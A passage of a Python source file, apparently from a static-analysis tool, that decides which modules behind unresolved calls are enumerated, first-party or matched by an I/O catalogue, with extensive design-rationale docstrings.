    header (``["cstdlib", "stdlib"]``, :data:`_CXX_C_LIBRARY_HEADERS`,
    WI-hilot). The last spelling is the catalogue's key, which is what the
    coverage gate reports for an unenumerated disjunct.

    A ``module-set-`` handle is read as the list it names
    (:func:`module_sets.expand_module_slot`, INV-jahuf): c and cpp store a
    slot of two or more headers once and put the handle in the slot, so this
    function and :func:`_module_hint_candidates` are where the list comes back.
    """
    groups: list[list[str]] = []
    for raw in expand_module_slot(module_hint).split(","):
        part = raw.strip()
        if not part:
            continue
        spellings = [part]
        for suffix in _HEADER_SUFFIXES:
            if part.endswith(suffix):
                spellings.append(part[: -len(suffix)])
                break
        if language in _INCLUDE_SLOT_LANGUAGES:
            c_stem = _CXX_C_LIBRARY_HEADERS.get(part)
            if c_stem is not None:
                spellings.append(c_stem)
        groups.append(spellings)
    return groups


class SlotEnumeration(NamedTuple):
    """:func:`unenumerated_disjuncts`'s answer: the slot's disjuncts, and those
    the catalogue has not enumerated, each as its spellings (the last is the
    catalogue's key, the spelling a reader is told)."""

    disjuncts: list[list[str]]
    unenumerated: list[list[str]]

    @property
    def all_enumerated(self) -> bool:
        """Every module the call could come from was enumerated: an unmatched
        call through this slot is an examined negative."""
        return bool(self.disjuncts) and not self.unenumerated


def unenumerated_disjuncts(
    catalog: "IoBoundaryCatalog", module_hint: str, *, type_owner: str | None = None,
) -> SlotEnumeration:
    """THE ONE ANSWER to "which module is behind this unclassified call" (WI-tobit).

    The ALL rule (INV-zimud). A non-match is informative only if EVERY module
    the call could have come from was enumerated: cpp's ``#include`` set
    (stored as a ``module-set-`` handle) says the call could come from any
    included header, so one unenumerated header leaves the call genuinely
    unexamined, and an ANY answer would let a single enumerated header vouch
    for a file that also includes twenty that are not. The whole joined slot
    handed to ``module_io_is_enumerated`` would be a pseudo-module no
    ``module_completeness`` entry can ever match.

    Asked by verify-claims' module coverage (``_adjudicate_external_modules``)
    and by io-boundaries' ``external_potential`` bucket, which both report an
    unenumerated slot ONE MODULE PER UNENUMERATED DISJUNCT under the
    catalogue's key (``sys/socket``), never the opaque handle.

    ``type_owner`` is the call edge's ``slot_type_owner`` stamp, if any
    (:meth:`IoBoundaryCatalog.module_io_is_enumerated`).
    """
    disjuncts = module_hint_disjuncts(module_hint, catalog.language)
    # A type-owner stamp is the producer's statement about a one-module slot:
    # a disjunction is a list of candidate modules, never a receiver's type.
    owner = type_owner if len(disjuncts) == 1 else None
    return SlotEnumeration(disjuncts, [
        spellings for spellings in disjuncts
        if not any(catalog.module_io_is_enumerated(s, type_owner=owner) for s in spellings)
    ])


def slot_names_one_owner(module_hint: str) -> bool:
    """Whether a multi-module slot lists alternative packages for ONE owner.

    ``lookup_with_module``'s method-on-a-disjunction arm (INV-nizom) reads a
    disjunctive slot as FILE CONTEXT (ADR-0059; INV-zikab step 4). cpp's ``#include`` set says only that the
    call could come from any included header, so a ``method``-stamped call on
    such a slot is refused a function row (``fut.wait()`` is not POSIX
    ``wait``). Java emits a disjunction of another kind. For
    ``System.currentTimeMillis()`` in a file with wildcard imports,
    ``_wildcard_candidate_slot`` lists every package the receiver NAME could
    come from (``redis.clients.jedis.System,...,java.lang.System``). Every
    disjunct names the one owner the source wrote before the dot, so the slot is
    receiver evidence as a single module is, only less sure of the package.
    Read as file context, it would refuse function rows to every qualified
    static, so java's statics could not be keyed as the functions they are.

    THE TEST IS STRUCTURAL AND LANGUAGE-NEUTRAL. There are two or more
    disjuncts, and all of them end in the same final component once separators
    are folded and any header suffix is stripped. A single disjunct returns
    False, so the arm's arity rule decides it.

    THE STATED LIMIT. Two headers sharing a basename, and nothing else
    (``wait.h`` with ``sys/wait.h``), read as one owner. A method call on a
    ``std::future`` needs ``<future>``, which breaks the tie, so the
    ``fut.wait()`` case is unaffected.
    """
    groups = module_hint_disjuncts(module_hint)
    if len(groups) < 2:
        return False
    finals = {
        normalize_module_separators(spellings[-1]).rsplit(".", 1)[-1]
        for spellings in groups
    }
    return len(finals) == 1


def normalize_module_separators(name: str) -> str:
    """Fold ``::`` and ``/`` into ``.`` so two spellings of one module compare equal.

    ONE HOME FOR THIS NORMALISATION (WI-ribuz, LIVE.md rule 7). Comparisons of
    module spellings fold through here, so both sides and both separators are
    treated alike. An asymmetric fold is not cosmetic: a repository's own
    ``lib/utils`` would never match its own analyzed ``lib.utils``, and the repo's own module would
    be reported as a third-party one whose I/O had never been examined (INV-juvul).

    ``::`` is folded before ``/`` deliberately — folding ``/`` first would turn a Rust
    path that somehow carried both into a different component split. Neither separator
    is legal INSIDE a module component in any catalogued language, so the fold cannot
    merge two components that were distinct.
    """
    return name.replace("::", ".").replace("/", ".")


@dataclass(frozen=True)
class FirstPartyModuleGrammar:
    """How one language spells a module reference that is FIRST-PARTY BY DEFINITION.

    Not a heuristic and not a measurement — a fact about the language's own
    resolution rules, which is what lets the boundary gate suppress an entry
    without any risk of hiding a real dependency.

    Attributes:
        self_reference_components: leading path components that resolve inside the
            current compilation unit. Matched as a whole FIRST COMPONENT, never as a
            string prefix — ``cratedb``, ``superstruct`` and ``selfie`` are real crate
            names, and a ``startswith`` rule would swallow all three.
        relative_specifiers: whether a module beginning ``.``/``..`` names a path
            relative to the importing file. RELATIVE ONLY — an ABSOLUTE path is
            excluded on purpose, because ``/usr/include/openssl/ssl.h`` is a system
            header this analysis did not read, and suppressing it would be exactly the
            false clean verdict this gate exists to prevent.
        basis: the language rule the entry rests on, so a reader can check it. An
            EMPTY grammar needs this more than a populated one, because "this language
            has no self-reference spelling" is the claim that fails open.
    """

    language: str  # axis: language
    basis: str  # axis: free-text — prose naming the language rule the entry rests on, so a reader can check it; deliberately unparsed.
    self_reference_components: frozenset[str] = frozenset()
    relative_specifiers: bool = False


#: Every language the boundary gate can reach, pinned by
#: ``test_first_party_module_grammar.py::TestEveryCataloguedLanguageDeclaresItsGrammar``.
#: An EMPTY grammar is an answer, not an omission — but it has to be written down,
#: because without an entry a python-shaped rule ends up silently applied to a
#: language nobody asked the question about.
#:
#: MEASURED entries say which repository the rule was observed firing on. DECLARED
#: entries rest on the language definition alone and were not observed in the measured
#: corpus; both are exact, and the distinction is recorded rather than smoothed over.
FIRST_PARTY_MODULE_GRAMMARS: dict[str, FirstPartyModuleGrammar] = {
    "rust": FirstPartyModuleGrammar(
        language="rust",
        self_reference_components=frozenset({"crate", "super", "self"}),
        basis="Rust reference, Paths: `crate`, `self` and `super` are path "
              "qualifiers that resolve within the current crate. All three are "
              "reserved words, so Cargo cannot publish a package under any of "
              "them and no dependency set can contain one. MEASURED on bellman, "
              "where 5 of 23 reported modules were `crate.*` / `super.*`.",
    ),
    "javascript": FirstPartyModuleGrammar(
        language="javascript",
        relative_specifiers=True,
        basis="CommonJS `require()` and ESM resolution: a specifier beginning "
              "`./` or `../` is resolved as a path relative to the importing "
              "file and is never looked up in `node_modules`, so it cannot name "
              "a registry package. MEASURED on express, where 6 of 17 reported "
              "modules were relative specifiers.",
    ),
    "typescript": FirstPartyModuleGrammar(
        language="typescript",
        relative_specifiers=True,
        basis="Shares JavaScript's module resolution (TypeScript handbook, "
              "Module Resolution); a relative specifier is a path. DECLARED "
              "from the language definition — typescript resolves to the "
              "javascript catalogue by alias and was not separately measured.",
    ),
    "python": FirstPartyModuleGrammar(
        language="python",
        relative_specifiers=True,
        basis="Python reference 7.11: a leading dot in `from . import x` / "
              "`from ..pkg import y` is an explicit relative import, resolved "
              "against the current package. PyPI forbids a distribution name "
              "beginning with a dot, so the spelling is unambiguous. DECLARED "
              "from the language definition — not observed firing in the "
              "measured corpus.",
    ),
    "c": FirstPartyModuleGrammar(
        language="c",
        relative_specifiers=True,
        basis="A quoted `#include \"../util.h\"` is resolved against the "
              "including file's directory before any system path. Only the "
              "relative form qualifies: an ABSOLUTE include names a system "
              "header this analysis did not read. DECLARED from the language "
              "definition — not observed firing in the measured corpus.",
    ),
    "cpp": FirstPartyModuleGrammar(
        language="cpp",
        relative_specifiers=True,
        basis="Same quoted-include rule as C. DECLARED from the language "
              "definition — not observed firing in the measured corpus.",
    ),
    "objc": FirstPartyModuleGrammar(
        language="objc",
        relative_specifiers=True,
        basis="Same quoted-include rule as C; `#import` differs only in "
              "idempotence, not in resolution. DECLARED from the language "
              "definition — not observed firing in the measured corpus.",
    ),
    "go": FirstPartyModuleGrammar(
        language="go",
        basis="EMPTY, and not for lack of looking. Go modules FORBID relative "
              "import paths (`go help importpath`), and a file refers to its "
              "own package by unqualified identifier with no module prefix at "
              "all, so there is no spelling to suppress. Declaring the empty "
              "grammar is the noisier direction and therefore the safe one.",
    ),
    "java": FirstPartyModuleGrammar(
        language="java",
        basis="EMPTY. JLS 7.1: package names in a declaration or import are "
              "fully qualified; Java has no relative import form and no "
              "self-reference package keyword.",
    ),
    "kotlin": FirstPartyModuleGrammar(
        language="kotlin",
        basis="EMPTY. Kotlin imports are fully qualified like Java's; there is "
              "no relative import form.",
    ),
    "scala": FirstPartyModuleGrammar(
        language="scala",
        basis="EMPTY for this gate. Scala DOES have relative imports and a "
              "`_root_` qualifier, but both are spelled as ordinary "
              "identifiers rather than with a reserved leading separator, so "
              "no exact rule over the module slot exists. Suppressing on a "
              "guess here would hide real dependencies; left noisy on purpose.",
    ),
    "groovy": FirstPartyModuleGrammar(
        language="groovy",
        basis="EMPTY. Shares Java's fully-qualified import grammar (it "
              "resolves to the java catalogue by alias).",
    ),
    "haskell": FirstPartyModuleGrammar(
        language="haskell",
        basis="EMPTY. Haskell module names are absolute, hierarchical and "
              "capitalised (Haskell 2010 report 5.1); there is no relative "
              "form and no self-reference keyword.",
    ),
    "elixir": FirstPartyModuleGrammar(
        language="elixir",
        basis="EMPTY. Aliases are absolute atoms (`MyApp.Repo`); `__MODULE__` "
              "is a macro that expands to the absolute name rather than a "
              "path component that could appear in a module slot.",
    ),
    "erlang": FirstPartyModuleGrammar(
        language="erlang",
        basis="EMPTY. Module names are flat atoms with no hierarchy, so there "
              "is no relative or self-referential spelling to detect.",
    ),
    "swift": FirstPartyModuleGrammar(
        language="swift",
        basis="EMPTY. Swift imports name a MODULE, not a path; the `Self` "
              "keyword is a type reference and never appears in a module slot.",
    ),
    "bash": FirstPartyModuleGrammar(
        language="bash",
        basis="EMPTY for this gate, and this one is a deliberate refusal. "
              "`source ./lib.sh` IS relative, but bash resolves it against the "
              "CALLER'S WORKING DIRECTORY rather than the script's own "
              "location, so a relative path is not evidence about which file "
              "was read. The premise the other entries rest on does not hold "
              "here.",
    ),
}


#: Directory names whose contents are OTHER PEOPLE'S CODE (they are
#: ``discovery.DEPENDENCY_DIR_NAMES``, pinned by
#: ``test_first_party_module_grammar.py``). A relative specifier that passes
#: through one -- ``require('../node_modules/axios')``, ``./vendor/jquery`` --
#: is a path, but a path to dependency source, so it is not first-party in the
#: sense the coverage gate cares about (INV-juvul). Installed copies are not
#: read by default (ADR-0004 §"Installed dependency source"); a COMMITTED
#: ``vendor/`` is read, as tier 3, and a call into it is still reported
#: here -- the withholding direction, a report the reader can dismiss, never a
#: suppressed one. Build outputs (``dist``, ``build``) are deliberately NOT
#: here: they are the repository's own source, compiled, and the source itself
#: was read.
UNREAD_DEPENDENCY_DIRS: frozenset[str] = frozenset({"node_modules", "vendor"})


def _relative_path_reaches_unread_code(module: str, importer: str | None) -> bool:
    """Does this relative specifier name code the analysis cannot have read?

    Two exact cases. A component that is a dependency directory (whole
    component: ``vendored`` is not ``vendor``). Or, when the importing file is
    known, a path that resolves ABOVE the analysed root -- ``../../shared/x``
    from ``lib/a.js``. With no importer the second question cannot be asked,
    and it is not guessed.
    """
    if any(part in UNREAD_DEPENDENCY_DIRS for part in module.split("/")):
        return True
    if importer:
        resolved = posixpath.normpath(
            posixpath.join(posixpath.dirname(importer), module),
        )
        if resolved == ".." or resolved.startswith("../"):
            return True
    return False


def is_definitionally_first_party(
    language: str, module: str, importer: str | None = None,
) -> bool:
    """Whether ``language``'s own rules make ``module`` a reference into this repo.

    FAILS OPEN, and that is the opposite of :mod:`analyzer_disclosure`'s direction
    because the two defaults are unsafe in opposite ways. A missing method-call
    declaration means "I could not see it" and must fail CLOSED. A missing first-party
    grammar means "I know of no reason to suppress this", and suppressing on a rule
    nobody wrote down is what would hide a real dependency. So an unknown language
    suppresses nothing; the parity gate over
    :data:`FIRST_PARTY_MODULE_GRAMMARS` is what keeps that from being silent.

    ``module`` is the RAW module slot, not a normalised one — ``../`` must be read as a
    relative specifier before ``/`` is folded into ``.``, which would otherwise spell it
    ``...``.

    A RELATIVE SPECIFIER IS A PATH, NOT A VERDICT (INV-juvul). It names the
    repository's own code only when the path lands on source this analysis read:
    one through ``node_modules`` / ``vendor`` lands on installed or vendored
    third-party code discovery skips, and one climbing above the analysed root
    (decidable only given ``importer``, the importing file's repo-relative path)
    lands outside the tree. Both stay reported. That only ever adds a report.
    """
    grammar = FIRST_PARTY_MODULE_GRAMMARS.get(language)
    if grammar is None:
        return False
    if grammar.relative_specifiers:
        # A LEADING `.`, never a leading `/`. The absolute case names a path on the
        # analysing machine's filesystem — a system header, a vendored checkout
        # outside the repo — which this analysis did not read.
        head = module.split("/", 1)[0]
        if head in (".", "..") and not _relative_path_reaches_unread_code(
            module, importer,
        ):
            return True
    if grammar.self_reference_components:
        first = normalize_module_separators(module).split(".", 1)[0]
        if first in grammar.self_reference_components:
            return True
    return False


def analyzed_modules(srcs: Iterable[str]) -> set[str]:
    """Module-shaped names whose SOURCE this analysis actually read.

    Derived from the edges' ``src`` ids, which always name an in-repo symbol
    and so always carry a file path
    (``python:app/config.py:3-9:load:function``); the separator is normalised
    so ``app/config`` compares against a dotted ``app.config``. Nodes are not
    consulted — every analyzed file that participates in any edge appears
    here, and the function's callers already hold the edges.

    THE NORMALISATION MUST BE TWO-SIDED (INV-juvul). :func:`is_analyzed_module`
    folds the callee side too; otherwise express's own ``lib/utils`` could not
    match its own analyzed ``lib.utils`` and the repo's own module would be
    reported as an unexamined third-party one. Both sides route through
    :func:`normalize_module_separators`, which is the single home for the fold.
    """
    analyzed: set[str] = set()
    from .taint import _module_from_symbol_path

    for src in srcs:
        module = _module_from_symbol_path(src)
        if module:
            analyzed.add(normalize_module_separators(module))
    return analyzed


def is_analyzed_module(module: str, analyzed: set[str]) -> bool:
    """Whether ``module`` names source this analysis read.

    Tests the WHOLE spelling, then ONE shortening step, because the module slot
    may carry a trailing class name — ``app.config.Loader`` for a callee defined
    in ``app/config.py``. It does NOT test every dotted prefix down to a single
    component: that would also license ``os.path`` → ``os``, so a repo owning
    ``myapp/os/helpers.py`` would vouch for the standard library ``os`` and the
    disclosure would go silent over an unexamined module (INV-lakom). The
    bounds and the reasoning for each are at the call site below.

    EACH PREFIX IS MATCHED AS A COMPONENT-BOUNDED SUFFIX of an analyzed path,
    not by set membership (INV-liloh). ``analyzed`` derives from SRC file paths
    — ``packages.hypergumbo-core.src.hypergumbo_core.cli`` — while an
    unresolved callee slot carries the IMPORT name — ``hypergumbo_core.scip``
    — and exact membership can never bridge the packaging prefix, so every
    src-layout repo's own modules would read as catalogue gaps in a gate whose
    whole purpose is to exclude them. This is the relation
    :func:`_module_from_symbol_path`'s docstring states ("suffix-matches
    hypergumbo_core.cli").

    The relation is a component-bounded INFIX, not a suffix: an analyzed
    entry keeps its file stem (``….hypergumbo_core.scip.loader``), so the
    callee package ``hypergumbo_core.scip`` appears INSIDE it, dot-bounded on
    both sides. Bounding at components is load-bearing — ``hypergumbo_core``
    ends with ``core`` while sharing no component, and bare string
    containment misfires in several languages.

    BOTH SIDES ARE SEPARATOR-NORMALISED (INV-juvul). Folding only ``analyzed``
    would leave the comparison unable to see a match in any language that
    spells a module with ``/`` or ``::`` — express's ``lib/utils``, and every
    Go import path.

    WHAT THAT WIDENS: the folded spelling is tested WHOLE, so the only
    suppression it adds is a module whose ENTIRE path is a component-bounded
    infix of a path this analysis read. ``github.com/other/modules/caddyhttp``
    is NOT suppressed by a repo owning ``modules/caddyhttp`` — the folded
    module is longer than the analyzed entry and the infix runs the other way.
    Pinned in both directions by
    ``test_a_repos_own_slash_spelled_package_IS_suppressed`` and
    ``test_normalisation_alone_does_not_vouch_for_an_unread_module``.

    WHAT THIS FUNCTION CANNOT ANSWER, and why it is not the only test: a callee slot carrying a RESERVED KEYWORD (``crate::``, ``super::``)
    or a RELATIVE PATH (``../post``) names first-party code under no
    normalisation at all, because a keyword is not a name and a relative
    specifier is meaningless until resolved against the importing file. That
    question belongs to the language, and
    :func:`is_definitionally_first_party` answers it.
    """
    parts = module.split(".")
    if _component_infix_of_any(module, analyzed):
        return True
    # SHORTENING IS BOUNDED BY ITS OWN PURPOSE (INV-lakom). It exists to strip
    # a trailing TYPE name off a callee slot -- ``app.config.Loader`` for a
    # callee defined in ``app/config.py`` -- and that is ONE component.
    # Unbounded, walking every prefix down to a single component, it would
    # equally license ``os.path`` -> ``os`` and ``crypto.tls`` -> ``crypto``: a
    # repo owning ``myapp/os/helpers.py`` and calling ``os.path.join`` would
    # report coverage COMPLETE over the standard library ``os`` -- a clean
    # verdict over a module nothing examined, produced by a directory-name
    # collision.
    #
    # TWO BOUNDS, EACH FOR ITS OWN REASON.
    #   ONE STEP, because that is the length of a type name. A nested class
    #     (``app.config.Loader.Inner``) would need two and is NOT licensed;
    #     it reports a gap, which is the safe direction.
    #   NEVER TO A SINGLE COMPONENT, because a bare ``os`` / ``crypto`` /
    #     ``json`` / ``time`` is precisely the spelling that collides with an
    #     ordinary directory name -- and the analyzed set is matched as a
    #     component-bounded INFIX (it has to be, to tolerate packaging
    #     prefixes), which makes a one-component needle match almost anywhere.
    #
    # NOT "match the shortened form as a SUFFIX instead": the src-layout callee
    # ``hypergumbo_core.scip._generated`` shortens to ``hypergumbo_core.scip``,
    # which sits INSIDE
    # ``packages.hypergumbo-core.src.hypergumbo_core.scip.loader`` and is not a
    # suffix of it (INV-liloh).
    if len(parts) >= 3 and _component_infix_of_any(
        ".".join(parts[:-1]), analyzed,
    ):
        return True
    # THE SEPARATOR FOLD IS TESTED WHOLE, NEVER SHORTENED, and the asymmetry is
    # the whole point (INV-juvul). Folding first and then shortening as above
    # would be wrong: with ``/`` folded, ``os/exec`` becomes two components,
    # shortening gives ``os``, and caddy's own ``internal/filesystems/os.go``
    # matches — suppressing the SUBPROCESS module from the disclosure, along
    # with ``crypto/tls``, ``crypto/x509`` and more of Go's stdlib, because the
    # repo happens to own a file called ``crypto.go``, all in the false-clean
    # direction.
    #
    # Shortening is for stripping a trailing TYPE off a dotted callee slot
    # (``app.config.Loader`` → ``app.config``); it is not licensed by a change
    # of separator. So the folded spelling gets exactly one question — does the
    # WHOLE module name a path this analysis read — which is what express's
    # ``lib/utils`` vs ``lib.utils`` needed and all it needed.
    folded = normalize_module_separators(module)
    if folded != module and _component_infix_of_any(folded, analyzed):
        return True
    return False


def is_first_party_package(module: str, packages: AbstractSet[str]) -> bool:
    """Whether ``module`` is a name THIS REPOSITORY PUBLISHES ITSELF UNDER, or a
    subpackage of one (INV-vivok).

    THE THIRD FIRST-PARTY MECHANISM, asked last because it is the only one that
    needs a fact from outside the edge set. ``is_analyzed_module`` derives
    first-party-ness from SRC FILE PATHS and ``is_definitionally_first_party``
    from the language's own path grammar; neither can bridge a manifest name to
    a directory layout. caddy shows the gap: its RELATIVE spellings
    (``modules/caddyhttp``) are suppressed by the path test, while without this
    one ``github.com/caddyserver/caddy/v2/modules/caddyhttp`` would be
    reported, judging ONE package two ways by how the importing file spelled it.

    A SUBPACKAGE IS FIRST-PARTY TOO. That is what a Go module path means — every
    import under ``github.com/caddyserver/caddy/v2/`` is code in this
    repository — and it is what a Rust crate name means when the callee slot
    carries a trailing type (``bellman.VerificationError``).

    COMPONENT-BOUNDED, and this is the load-bearing half. Suppression here can
    only ever HIDE a genuine third-party module, so ``caddy`` must not swallow
    a dependency named ``caddyserver`` and ``bellman`` must not swallow
    ``bellmanx``. The bound is the same one ``is_analyzed_module`` uses and for
    the same reason: a bare ``startswith`` misfires on names that merely share
    a prefix.

    Both sides route through :func:`normalize_module_separators` —
    the single home for the fold (WI-ribuz) — so a Go path's ``/`` and a Rust
    path's ``::`` compare against the dotted callee spelling. Unlike
    ``is_analyzed_module`` the fold is safe to apply WHOLE here without a
    shortening step, because nothing is shortened: the comparison is against a
    declared name, not against a set of file paths that might collide with a
    stdlib module after truncation.
    """
    if not packages:
        return False
    folded = normalize_module_separators(module)
    for package in packages:
        own = normalize_module_separators(package)
        if folded == own or folded.startswith(own + "."):
            return True
    return False


def _component_infix_of_any(name: str, analyzed: set[str]) -> bool:
    """Whether ``name`` sits inside any analyzed path, bounded at components.

    Bounding is load-bearing: ``hypergumbo_core`` ends with ``core`` while
    sharing no component, so bare string containment matches paths that name
    unrelated code.
    """
    needle = "." + name + "."
    for a in analyzed:
        if a == name or needle in "." + a + ".":
            return True
    return False


def is_first_party_module(
    language: str, module: str, *, importer: str | None,
    analyzed: set[str], packages: AbstractSet[str] = frozenset(),
) -> bool:
    """THE ONE ANSWER to "is this unresolved callee the repository's own code".

    Three mechanisms, cheapest and most general first (each docstring says
    what the others cannot see): the module names source this analysis read
    (:func:`is_analyzed_module`), the language's own grammar marks it
    first-party (:func:`is_definitionally_first_party`, given the importing
    file), or it is a name the repository publishes itself under
    (:func:`is_first_party_package`, from the manifests). verify-claims
    suppresses such a module from its coverage gate; io-boundaries lists it
    under ``untraced_modules["first_party"]`` rather than as a dependency
    or runtime module (WI-tobit). One predicate, so the two never disagree
    about which modules are the repository's own.
    """
    return (
        is_analyzed_module(module, analyzed)
        or is_definitionally_first_party(language, module, importer=importer)
        or is_first_party_package(module, packages)
    )


def _extra_component_names_a_type(parent_raw: str, extra_raw: str) -> bool:
    """Does the first EXTRA path component name a type inside ``parent``?

    THE ONE HOME of arm 2's discriminator (WI-zozun). When one module path is
    a strict component-prefix of the other, the first extra component is
    either a TYPE inside the matched module (``os/exec`` + ``Cmd``) or a
    SIBLING module that merely shares the prefix (``net/http`` + ``fcgi``).

    A type is spelled differently from the module it lives in; a sibling
    module is spelled the same way. So the answer is whether the extra
    component's case DISAGREES with the component it follows -- compared
    within the longer path, never across the two paths.

    WHY NOT ``extra[:1].isupper()``. That encodes Go's "capitals mean types"
    in a predicate that takes no language and serves fifteen catalogues, and
    it is CONSTANT-TRUE wherever module names are capitalised (haskell, swift,
    objc, much of elixir), where it names siblings as types: elixir's
    ``IO.ANSI.format`` builds chardata and performs no I/O, and
    ``Req.Request.merge_options`` is struct manipulation. For a lowercase
    parent the two tests are identical, so every match the docstring of
    :func:`_module_matches` documents holds under either.

    WHAT THIS CANNOT SEE, stated deliberately: ``Data.
    ByteString + Lazy`` (a parallel API that really does read files) and
    ``Req + Response`` (which does not send) are orthographically identical.
    That difference is semantic, and the catalogue carries it -- the haskell
    siblings have their own rows and arrive through arm 1 -- rather than a
    spelling rule pretending to.
    """
    if not extra_raw:
        return False
    return extra_raw[:1].isupper() != parent_raw[:1].isupper()


def _module_matches(
    catalog_module: str, edge_module_hint: str, *, hint_is_path: bool = False,
) -> bool:
    """Check if a catalog entry's module matches the edge's module hint.

    Matching is COMPONENT-AWARE, not substring (WI-zazul):
    - Go: catalog has ``net.Conn``, edge has ``net.Conn`` → match
    - Go: catalog has ``os``, edge has ``os`` → match
    - Go: catalog has ``net.Conn``, edge has ``crypto/rand`` → no match
    - Go: catalog has ``os/exec``, edge has ``os.exec.Cmd`` → match (a TYPE)
    - Go: catalog has ``net/http``, edge has ``net/http/fcgi`` → no match
      (a SIBLING PACKAGE, and fcgi.Get is not net/http.Get)
    - Rust: catalog has ``std::fs``, edge has ``std::fs::File`` → match
    - Java: catalog has ``java.io``, edge has ``java.io.FileInputStream`` → match
    - Java: catalog has ``java.lang.System``, edge has ``System`` → match
      (unqualified reference — a component SUFFIX, not a prefix)
    - Go: catalog has ``net/http``, edge has ``http`` → match (same reason:
      source spells it ``http.Get`` after importing ``net/http``)
    - Python: catalog has ``csv``, edge has ``mycsvlib.csv`` → no match
      (the HINT carries the extra leading components: a different owner)
    - TS: catalog has ``http``, edge has ``@/services/http`` → no match
      (a project's own tsconfig path alias, not node's ``http``)
    - Swift: catalog has ``Channel``, edge has ``channel`` → match
    - Swift: catalog has ``ChannelHandlerContext``, edge has ``context`` → match
    - Swift: catalog has ``NonBlockingFileIO``, edge has ``fileIO`` → match

    WHY NOT SUBSTRING (``cm in em or em in cm`` after folding ``::`` and ``/``
    into ``.``). Many catalog sink modules are four characters or fewer
    (``os``, ``io``, ``fs``, ``net``, ``log``, ``sys``, ``rpc``, ``ssl`` …), so
    each would match any module whose normalised path merely *contained* it:
    ``os`` would match ``chaos``, ``log`` ``dialog``, and a module path ending
    in ``grpc`` the ``grpc`` catalog entry. That produces non-realizable sinks
    — d3's ``log`` (the logarithm) as a logging sink, and
    ``net/http/httptest.NewRequest``, the *test* request constructor which
    performs no network IO, as a network sink.

    WHY CASE DECIDES THE STRICT-PREFIX CASE, AND WHICH CASE TEST. The obvious
    fix — keep ``/`` distinct from ``.`` so a package path can never be
    confused with a member — does not work here, because the Go analyzer emits
    ``os.exec.Cmd`` for what the catalog spells ``os/exec``. The separator is
    therefore not reliable evidence of a package boundary. What *is* reliable
    is that a TYPE is spelled differently from the module it sits in while a
    SIBLING MODULE is spelled the same way. So when one side is a strict
    component-prefix of the other, the first extra component decides by
    whether its case DISAGREES with the component it follows
    (:func:`_extra_component_names_a_type`): ``exec``→``Cmd``,
    ``fs``→``File``, ``io``→``FileInputStream`` are types; ``http``→``fcgi``
    and ``ByteString``→``Lazy`` are siblings. Asking "is the extra component
    capitalised" instead would encode Go's convention, constant-true in every
    language whose module names are capitalised (WI-zozun).

    DIRECTION IS THE SAFETY PROPERTY OF THE SWIFT CARVE-OUT. Swift hints are
    receiver *variable* names (camelCase) against PascalCase catalog types, and
    the variable is often the type's trailing word — ``fileIO`` for
    ``NonBlockingFileIO``. Component matching cannot express that, so it is an
    explicit carve-out restricted to the case where the CATALOG name ends with
    the HINT. The reverse direction is precisely the bug: ``chaos`` ends with
    ``os``. The suffix must also start on a capital, so it names a whole word
    rather than landing mid-token.

    THE SUFFIX ARM HAS ONE DIRECTION FOR A MODULE SLOT (WI-mujod). Dropped
    qualification means the HINT is the unqualified tail of the ROW's
    qualified module, so the row is the longer side. The other direction --
    the hint carries LEADING components the row does not -- is a
    MORE-qualified owner path, and under ADR-0051's axiom (the slot names an
    owner path) that is a different owner: allowing it would make
    ``mycsvlib.csv.writer`` stdlib ``csv.writer`` (fs_write) and a project's
    ``@/services/http`` node's ``http`` (net_send). Go rows are keyed by their
    full import path (``path/filepath``, ``google.golang.org/grpc``), which
    the go analyzer stamps, so arm 1 matches them without this direction.

    ``hint_is_path=True`` RESTORES THE DIRECTION, for exactly one caller:
    taint's resolved-edge gate, which compares a catalogue module against a
    module DERIVED FROM A FILE PATH
    (``packages.hypergumbo-core.src.hypergumbo_core.cli``). There the leading
    components are checkout directories, not owner identity. The module-slot
    filter (:func:`named_lookup_arm`) never passes it.

    Known tradeoff: an extra component
    spelled like its parent blocks a match even where it is a parallel API
    with the same I/O surface (haskell's ``Data.ByteString.Lazy``), so this
    UNDER-matches there. That is the safe direction for a sink catalog — a
    missed sink is a gap, a spurious one is a false claim about the program's
    behaviour — and the catalogue closes the gap by giving such siblings
    their own rows, which arm 1 matches exactly.
    """
    # Normalize separators, but keep the raw (unfolded) components too: the
    # strict-prefix rule needs original capitalisation to tell a type from a
    # sub-package.
    cm_parts_raw = normalize_module_separators(catalog_module).split(".")
    em_parts_raw = normalize_module_separators(edge_module_hint).split(".")
    cm_parts = [p.casefold() for p in cm_parts_raw]
    em_parts = [p.casefold() for p in em_parts_raw]

    if cm_parts == em_parts:
        return True

    shared = min(len(cm_parts), len(em_parts))
    if cm_parts[:shared] == em_parts[:shared]:
        # One is a strict component-prefix of the other. The first extra
        # component is either a type inside the matched module (match) or a
        # different module that merely shares a prefix (no match).
        longer_raw = (
            em_parts_raw if len(em_parts) > len(cm_parts) else cm_parts_raw
        )
        if _extra_component_names_a_type(
            longer_raw[shared - 1], longer_raw[shared],
        ):
            return True

    # Dropped qualification: one side is a component-SUFFIX of the other. This
    # is how source code normally spells these — Go writes `http.Get` after
    # importing `net/http`, and Java writes `System.in` for
    # `java.lang.System.in`, so the hint is routinely the unqualified tail of
    # the catalog's fully-qualified module. Whole components still have to
    # match, which is what keeps `os`/`chaos` and `grpc`/`…otlptracegrpc`
    # rejected.
    #
    # THE MATCHED COMPONENTS MUST ALSO AGREE IN CASE (INV-dijor). The question
    # is only whether the two sides are SPELLED THE SAME WAY, compared ACROSS
    # the two paths, which is language-neutral: in languages whose module
    # names are capitalised (haskell, swift, objc, much of elixir) both sides
    # are capitalised, so they agree and their matches stand. It does not ask
    # whether a component IS capitalised, which would encode Go's "capitals
    # mean types" in a predicate that takes no language.
    #
    # WHAT IT BUYS. The extra leading components are a NAMESPACE, but the
    # trailing component may be a TYPE (rows keyed as import path + type,
    # INV-safig). With both sides casefolded,
    # `github.com/gin-gonic/gin.Context` would be reachable from a bare
    # `context` — so `context.String("input-type")`, a urfave/cli flag
    # read on a PARAMETER named context, would classify as net_send. Many
    # catalogue rows carry a capitalised trailing component (python `Path`,
    # kotlin `File`, elixir `Repo`, haskell `ByteString`, rust `File`, go
    # `Context`), each otherwise matchable from a lowercase variable of the
    # same spelling.
    #
    # WHAT IT MUST NOT COST, and why the test file names each one. Java's
    # unqualified class references keep matching — `System` against
    # `java.lang.System`, both capitalised — and breaking that arm would lose
    # java's only ipc_recv row (INV-januj, INV-hahak). Go's `path/filepath`
    # and `google.golang.org/grpc` rows reached from a bare `filepath` /
    # `grpc` slot, true positives a naive capitalisation test would put at
    # risk, are lowercase on both sides and survive.
    #
